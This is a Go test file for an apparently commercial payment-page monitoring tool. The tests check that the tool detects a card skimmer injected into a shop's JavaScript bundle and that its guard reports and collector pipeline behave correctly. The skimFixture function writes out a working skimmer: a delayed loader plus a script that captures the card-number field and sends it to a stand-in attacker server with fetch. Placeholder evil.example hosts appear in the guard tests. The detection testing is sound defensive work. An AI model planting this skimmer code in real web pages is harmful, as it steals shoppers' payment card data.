// Copyright (c) Optimium Nexus LLC. All rights reserved.

package saf

import (
	"crypto/tls"
	"encoding/json"
	"encoding/pem"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// skimming fixture: the served HTML is clean; a loader injects, after the
// page load, a script from another origin that exfiltrates the card number.
func skimFixture(t *testing.T, inject *atomic.Bool) (shop, evil *httptest.Server, got *atomic.Int32) {
	got = &atomic.Int32{}
	evil = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/s.js" {
			w.Header().Set("Content-Type", "text/javascript")
			fmt.Fprintf(w, `document.addEventListener("change", function (e) {
  if (e.target && e.target.id === "cardnumber") { var d = btoa(JSON.stringify({n: e.target.value, t: Date.now()}));
    fetch(%q + "/c?d=" + encodeURIComponent(d), {mode: "no-cors"}); } }, true);`, "http://"+r.Host)
			return
		}
		got.Add(1)
		w.WriteHeader(204)
	}))
	shop = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/app.js":
			w.Header().Set("Content-Type", "text/javascript")
			if inject.Load() { // compromised first-party bundle: identical HTML, malicious loader
				fmt.Fprintf(w, `setTimeout(function(){var s=document.createElement("script");s.src=%q;document.head.appendChild(s);},300);`, evil.URL+"/s.js")
			} else {
				fmt.Fprint(w, `window.app = 1;`)
			}
		default:
			fmt.Fprint(w, `<!doctype html><html><head><script src="/app.js"></script><script>var cfg = {shop: "demo"};</script></head>
<body><form action="/pay" method="post"><input id="cardnumber" autocomplete="cc-number"><input id="cvc" name="cvc"><input id="exp" name="exp"></form></body></html>`)
		}
	}))
	t.Cleanup(shop.Close)
	t.Cleanup(evil.Close)
	return
}

func TestRuntimeBrowserSkimming(t *testing.T) {
	if findBrowser("") == "" {
		t.Skip("aucun Chromium disponible")
	}
	var inject atomic.Bool
	shop, evil, got := skimFixture(t, &inject)
	a := newTestApp(t)
	h := a.Handler()
	admin := ""
	a.Store.mu.RLock()
	for _, u := range a.Store.Users {
		admin = u.Username
	}
	a.Store.mu.RUnlock()
	_ = admin
	_ = h
	p := &PaymentPage{ID: "pay_t", Name: "Boutique", URL: shop.URL + "/checkout", Enabled: true, Runtime: true, CardTest: true, HostID: "web_pay_t", ReportToken: randToken(18)}
	a.Store.mu.Lock()
	a.Store.Hosts[p.HostID] = &Host{ID: p.HostID, Hostname: "Boutique", Platform: "web", Virtual: true, Criticality: 4}
	a.Store.Pages[p.ID] = p
	a.Store.mu.Unlock()

	if err := a.scanPage(p.ID, "test"); err != nil {
		t.Fatal(err)
	}
	t0 := time.Now()
	if err := a.runtimeScan(p.ID, "test"); err != nil { // clean baseline
		t.Fatal(err)
	}
	t.Logf("navigateur : %v", time.Since(t0).Round(time.Millisecond))
	a.Store.mu.RLock()
	nScripts, nOrigins := len(p.Scripts), len(p.Origins)
	a.Store.mu.RUnlock()
	if nScripts != 2 || nOrigins != 1 {
		t.Fatalf("baseline: %d scripts, %d origins: %+v", nScripts, nOrigins, p.Scripts)
	}

	inject.Store(true)
	// the static HTML scan sees only a modified app.js hash; the browser sees
	// the injected third-party script, the new origin and the exfiltration
	if err := a.runtimeScan(p.ID, "test"); err != nil {
		t.Fatal(err)
	}
	if got.Load() == 0 {
		t.Fatal("the skimmer fixture did not fire")
	}
	evs := a.Store.Events(func(e *Event) bool { return e.HostID == p.HostID }, 50)
	var injected, newOrigin, exfil *Event
	for _, e := range evs {
		switch {
		case strings.Contains(e.Path, "#script:"+evil.URL+"/s.js"):
			injected = e
		case strings.Contains(e.Path, "#origin:"+evil.URL):
			newOrigin = e
		case e.Action == "exfiltration":
			exfil = e
		}
	}
	if injected == nil || newOrigin == nil || exfil == nil {
		for _, e := range evs {
			t.Logf("%s %s %s", e.Action, e.Path, e.RawAction)
		}
		t.Fatalf("injected=%v origin=%v exfil=%v", injected != nil, newOrigin != nil, exfil != nil)
	}
	if exfil.Severity != "critical" || exfil.Risk != 100 || exfil.AlertID == "" {
		t.Fatalf("exfiltration must be a critical alert: %+v", exfil)
	}
	t.Logf("exfiltration : %s", exfil.RawAction)
}

func TestGuardAndCollector(t *testing.T) {
	a := newTestApp(t)
	p := &PaymentPage{ID: "pay_g", Name: "Paiement", URL: "https://paiement.banque.example/checkout", Enabled: true, HostID: "web_pay_g", ReportToken: "tok_" + randToken(12), GuardMin: 2}
	a.Store.mu.Lock()
	a.Store.Hosts[p.HostID] = &Host{ID: p.HostID, Hostname: "Paiement", Platform: "web", Virtual: true, Criticality: 4}
	a.Store.Pages[p.ID] = p
	a.Store.mu.Unlock()
	rep := func(sid string, scripts string, origins string) string {
		return fmt.Sprintf(`{"v":1,"sid":%q,"page":"https://paiement.banque.example/checkout","scripts":[%s],"origins":[%s]}`, sid, scripts, origins)
	}
	// first report seeds the inventory (no alert)
	if c := a.ingestGuard(p.ReportToken, []byte(rep("session-0001", `{"src":"https://paiement.banque.example/app.js"}`, `{"o":"https://paiement.banque.example","t":"script"}`))); c != 204 {
		t.Fatal(c)
	}
	evil := `{"src":"https://cdn-analytics.evil.example/x.js","late":true}`
	a.ingestGuard(p.ReportToken, []byte(rep("session-0002", evil, `{"o":"https://cdn-analytics.evil.example","t":"script"}`)))
	if n := len(a.Store.Events(func(e *Event) bool { return e.HostID == p.HostID }, 10)); n != 0 {
		t.Fatalf("one session (extension?) must not alert: %d", n)
	}
	// the same script seen in a second, independent session → alert
	a.Store.mu.Lock()
	a.Store.mu.Unlock()
	// delivered through the DMZ collector this time
	var mu sync.Mutex
	queue := []CollectedItem{{Seq: 7, Kind: "guard", Token: p.ReportToken, TS: time.Now(), Body: rep("session-0003", evil, `{"o":"https://cdn-analytics.evil.example","t":"script"}`)},
		{Seq: 8, Kind: "csp", Token: p.ReportToken, TS: time.Now(), Body: `{"csp-report":{"document-uri":"https://paiement.banque.example/checkout","blocked-uri":"https://skim.evil.example/k.js","effective-directive":"script-src-elem"}}`},
		{Seq: 9, Kind: "guard", Token: "unknown-token-xx", Body: rep("session-0004", evil, "")}}
	acked := int64(0)
	col := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer pull-token-0123456789abcdef" {
			w.WriteHeader(401)
			return
		}
		mu.Lock()
		defer mu.Unlock()
		switch r.URL.Path {
		case "/v1/pull":
			var out []CollectedItem
			for _, it := range queue {
				if it.Seq > acked {
					out = append(out, it)
				}
			}
			json.NewEncoder(w).Encode(out)
		case "/v1/ack":
			fmt.Sscan(r.URL.Query().Get("upto"), &acked)
		}
	}))
	defer col.Close()
	ca := string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: col.Certificate().Raw}))
	_ = tls.VersionTLS12
	n, err := a.pullCollector(Collector{Name: "dmz", URL: col.URL, Token: a.seal("pull-token-0123456789abcdef"), CA: ca})
	if err != nil || n != 3 || acked != 9 {
		t.Fatalf("pull: n=%d err=%v acked=%d", n, err, acked)
	}
	evs := a.Store.Events(func(e *Event) bool { return e.HostID == p.HostID }, 10)
	var g, o, csp bool
	for _, e := range evs {
		g = g || (e.Source == "guard" && strings.Contains(e.Path, "#script:https://cdn-analytics.evil.example/x.js"))
		o = o || strings.Contains(e.Path, "#origin:https://cdn-analytics.evil.example")
		csp = csp || e.Source == "csp"
	}
	if !g || !o || !csp {
		t.Fatalf("guard=%v origin=%v csp=%v (%d events)", g, o, csp, len(evs))
	}
	// wrong CA must be refused
	if _, err := a.pullCollector(Collector{Name: "x", URL: col.URL, Token: "pull-token-0123456789abcdef"}); err == nil {
		t.Fatal("collector with untrusted certificate accepted")
	}
}
